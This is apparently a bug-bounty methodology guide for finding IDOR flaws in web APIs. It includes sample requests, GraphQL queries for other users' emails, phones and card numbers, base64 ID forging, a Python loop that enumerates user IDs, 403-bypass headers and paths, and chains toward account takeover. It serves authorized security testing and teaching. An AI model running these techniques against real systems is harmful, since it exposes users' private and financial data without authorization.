# Hunt: Insecure Direct Object Reference (IDOR)

## Why IDOR Pays

IDOR is the #1 most-reported vulnerability on HackerOne. When chained with privilege escalation, it becomes Critical. Even standalone IDOR on sensitive data is High bounty.

## Finding IDOR Surfaces

### ID Patterns to Test
```
# Numeric sequential
/api/users/1234
/api/orders/5678
/api/documents/9999

# UUID (looks random but test anyway — sometimes client-generated)
/api/files/550e8400-e29b-41d4-a716-446655440000

# Base64-encoded IDs
/api/profile?id=dXNlcl8xMjM0  (decode first!)

# Hash-like IDs
/api/receipts/a1b2c3d4e5f6

# Encoded in request body
{"user_id": 1234, "action": "view"}

# In headers
X-User-ID: 1234

# In cookies
user_session=eyJ1c2VyX2lkIjogMTIzNH0=
```

### Functionality That Often Has IDOR
- **View/download files** — invoices, statements, receipts
- **Account management** — view/edit/delete other accounts
- **Order history** — view other users' orders
- **API key management** — read other users' API keys
- **Messaging** — read other users' messages
- **Admin actions** — promote/demote users
- **Password reset** — reset other users' passwords
- **Export data** — export account data for other users
- **Profile picture** — view private profile pictures

## Testing Methodology

### Step 1: Create Two Accounts
- Account A: `attacker@evil.com`
- Account B: `victim@test.com`

### Step 2: Map All IDs
Log in as Account B, perform every action, capture all object IDs:
```
user_id: 10002
order_id: 55667
document_id: abc123
session_token: xyz789
```

### Step 3: Test from Account A
Logged in as Account A, substitute Account B's IDs:
```http
GET /api/orders/55667 HTTP/1.1
Authorization: Bearer <Account_A_token>
```

If you get Account B's data → IDOR confirmed.

### Step 4: Escalate
- Try to **modify** (PUT/PATCH) Account B's resources
- Try to **delete** Account B's resources
- Try to access **admin-only** resources

## Advanced IDOR Techniques

### Indirect IDOR (via Reference Object)
Not always a direct ID in the URL. Look for:
```json
// Request
{"recipient": "user_10001"}

// Try:
{"recipient": "user_10002"}
```

### IDOR via Parameter Pollution
```
/api/invoice?id=1001&id=1002
```

### IDOR in Headers
```http
GET /api/account HTTP/1.1
X-Account-ID: 1001
```
Change to: `X-Account-ID: 1002`

### IDOR in Batch Requests
```json
// GraphQL
{
  users(ids: [1001, 1002, 1003]) {
    email
    phone
  }
}
```

### IDOR with Encoded IDs
```bash
# If ID looks like Base64
echo "dXNlcl8xMjM0" | base64 -d
# → user_1234

# Try encoding your target:
echo "user_1235" | base64
# → dXNlcl8xMjM1

# Replace in request
```

### IDOR in GraphQL
```graphql
# Try accessing another user's private data
query {
  user(id: "VICTIM_ID") {
    email
    phone
    paymentMethods {
      cardNumber
    }
  }
}
```

### Mass IDOR via Automation
```python
# Quick IDOR test script
import requests

attacker_token = "YOUR_TOKEN"
headers = {"Authorization": f"Bearer {attacker_token}"}

for user_id in range(1000, 1100):
    r = requests.get(f"https://target.com/api/users/{user_id}", headers=headers)
    if r.status_code == 200 and "email" in r.text:
        print(f"[IDOR] user_id={user_id}: {r.json().get('email')}")
```

## Bypasses

### When You Get 403:
```
# Try method change
PUT instead of GET
PATCH instead of PUT

# Add admin-looking headers
X-Admin: true
X-Internal: true
X-Forwarded-For: 127.0.0.1

# Try different API versions
/api/v1/users/1002  → 403
/api/v2/users/1002  → 200?
/api/mobile/users/1002  → 200?
/api/legacy/users/1002  → 200?

# Case variation
/API/Users/1002
/api/USERS/1002

# Trailing slash/extension
/api/users/1002/
/api/users/1002.json
/api/users/1002;
```

## Chaining IDOR for Maximum Impact

```
IDOR (read email) → Password Reset → Account Takeover → Critical
IDOR (read API key) → API Abuse → Business Logic Attack → Critical  
IDOR (read PII) → Data Breach Report → High + regulatory
IDOR (admin endpoint) → Privilege Escalation → Critical
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| IDOR → Account takeover | Critical |
| IDOR → Admin function access | Critical |
| IDOR → PII/financial data of any user | High |
| IDOR → Read another user's private content | Medium-High |
| IDOR → Read non-sensitive metadata | Low-Medium |
